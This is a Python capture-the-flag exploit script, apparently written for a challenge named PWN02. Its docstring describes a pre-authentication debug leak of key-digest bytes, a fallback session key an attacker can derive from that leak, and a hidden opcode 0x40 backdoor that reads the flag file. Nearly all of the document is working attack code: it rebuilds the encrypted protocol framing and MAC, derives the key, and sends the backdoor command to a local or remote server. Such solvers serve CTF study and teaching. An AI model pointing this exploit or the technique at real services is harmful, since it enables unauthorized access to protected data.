#!/usr/bin/env python3
"""
PWN02 solver.

Vulnerability / protocol notes (reverse-engineered from server + client,
see writeup.md for the full story):

1. do_hello() (opcode 1, sent before auth) requires the client to send a
   16-byte magic (two little-endian 64-bit constants: 0xbebafecaefbeadde and
   0x0807060504030201). If it matches, the server:
     - reads the local "keyfile" (<=0x40 bytes) and computes
         digest = SHA256(keyfile_bytes || b"svattt")
     - DEBUG-LEAKS the first 12 bytes of that digest, prefixed by the ASCII
       tag b"KEY_", hex-encoded, in the line "The key is <32 hex chars>\n"
       -- this happens *before* any authentication/authorization check, to
       ANY client that merely sends the correct magic.
     - sets sk_h = digest (full 32 bytes, kept secret server-side)
     - sets sk_l = SHA256((b"KEY_" + digest[0:12]) || b"svattt")   (32 bytes)
     - sets authed = 1 unconditionally, world = 0, expect_seq = 0

   Because sk_l's 16-byte input is exactly {b"KEY_", digest[0:12]} -- and we
   are handed digest[0:12] directly in the debug line -- an attacker can
   compute the FULL 32-byte sk_l locally without ever touching the real
   keyfile. sk_h (which also depends on the other 20 bytes of digest) stays
   unknown, but it doesn't matter: the server's "world==0" MAC-verification
   step tries sk_h first and *falls back to sk_l* on mismatch, jumping
   world straight to 2 (fully authenticated, chat dispatch unlocked) on
   success.

2. Authenticated-channel framing (post "authed=1"):
       u32 body_len
       body = u32 seq (LE) || ciphertext (body_len-12 bytes) || mac (8 bytes)
   mac      = SHA256(key(32B) || seq(4B LE) || ciphertext)[:8]
   keystream per 32-byte block i =
       SHA256(key(32B) || seq(4B LE) || u16(i, LE) || 0x0000)
   ciphertext = plaintext XOR keystream (plaintext[0] is the opcode byte).

3. Opcode 0x40 is an undocumented debug/backdoor command (not in the normal
   0..0x21 opcode table) that requires the first 68 bytes of its payload to
   contain the 4 bytes DE AD BE EF (as a little-endian dword) at offset
   0x40..0x43. If so, the server fopen()s "flag", freads it, and prints it
   back verbatim via printf("%s", ...). This is the actual RCE-free "flag
   read" primitive -- we never need a stack/heap corruption at all, just the
   above protocol/crypto design bug (secret material-derived-from-itself
   leaked pre-auth) to reach it.

This script implements the client-side protocol from scratch (no need for
the supplied `client` binary, which segfaults on this build) and drives the
exploit end-to-end: HELLO -> leak -> derive sk_l -> send backdoor opcode 0x40
-> print the flag.
"""

import hashlib
import os
import re
import struct
import sys

from pwnlib.tubes.process import process
from pwnlib.tubes.remote import remote
from pwnlib.context import context

context.log_level = "info"

HELLO_MAGIC = struct.pack("<Q", 0xBEBAFECAEFBEADDE) + struct.pack("<Q", 0x0807060504030201)
DOMAIN_SEP = b"svattt"


def sha256(b: bytes) -> bytes:
    return hashlib.sha256(b).digest()


def keystream_block(key: bytes, seq: int, block_idx: int) -> bytes:
    # SHA256(key(32B) || seq(4B LE) || block_idx(2B LE) || 0x0000)
    data = key + struct.pack("<I", seq) + struct.pack("<H", block_idx) + b"\x00\x00"
    return sha256(data)


def encrypt(key: bytes, seq: int, plaintext: bytes) -> bytes:
    out = bytearray(plaintext)
    off = 0
    blk = 0
    while off < len(out):
        chunk = min(32, len(out) - off)
        ks = keystream_block(key, seq, blk)
        for i in range(chunk):
            out[off + i] ^= ks[i]
        off += chunk
        blk += 1
    return bytes(out)


def mac8(key: bytes, seq: int, ciphertext: bytes) -> bytes:
    data = key + struct.pack("<I", seq) + ciphertext
    return sha256(data)[:8]


def build_authed_frame(key: bytes, seq: int, plaintext: bytes) -> bytes:
    ct = encrypt(key, seq, plaintext)
    mac = mac8(key, seq, ct)
    body = struct.pack("<I", seq) + ct + mac
    return struct.pack("<I", len(body)) + body


def build_simple_frame(opcode: int, payload: bytes) -> bytes:
    body = bytes([opcode]) + payload
    return struct.pack("<I", len(body)) + body


def connect():
    remote_env = os.environ.get("REMOTE")
    if remote_env:
        host, port = remote_env.split(":")
        io = remote(host, int(port))
    else:
        io = process(["./server"])
    return io


def main():
    io = connect()

    # --- Step 1: HELLO handshake, triggers the pre-auth debug key leak ---
    io.send(build_simple_frame(1, HELLO_MAGIC))
    line = io.recvline(timeout=5)
    print("[*] server said:", line)
    m = re.search(rb"The key is ([0-9a-f]{32})", line)
    if not m:
        print("[-] did not get the expected debug leak, aborting")
        sys.exit(1)
    leaked = bytes.fromhex(m.group(1).decode())
    tag, digest12 = leaked[:4], leaked[4:16]
    assert tag == b"KEY_", f"unexpected tag {tag!r}"
    print(f"[+] leaked digest[0:12] = {digest12.hex()}")

    # sk_l = SHA256((b"KEY_" + digest[0:12]) || b"svattt")   -- fully known
    sk_l = sha256(tag + digest12 + DOMAIN_SEP)
    print(f"[+] derived sk_l = {sk_l.hex()}")

    # --- Step 2: fire the opcode 0x40 flag backdoor over the authed channel.
    # world starts at 0 after HELLO; server tries sk_h first (unknown to us,
    # will mismatch) then falls back to sk_l, jumping world -> 2 directly on
    # our first authenticated message.
    data = bytearray(68)
    data[0x40:0x44] = struct.pack("<I", 0xDEADBEEF)
    plaintext = bytes([0x40]) + bytes(data)

    seq = 0  # expect_seq is reset to 0 right after a successful HELLO
    frame = build_authed_frame(sk_l, seq, plaintext)
    io.send(frame)

    # --- Step 3: read the flag back ---
    out = io.recvrepeat(timeout=5)
    print("[*] raw response:", out)

    flag = None
    fm = re.search(rb"[A-Za-z0-9_]*\{[^}]*\}", out)
    if fm:
        flag = fm.group(0).decode(errors="replace")

    if flag:
        print(f"[+] FLAG: {flag}")
    else:
        print("[-] no flag-looking string found; dumping raw bytes above")

    io.close()
    return flag


if __name__ == "__main__":
    main()
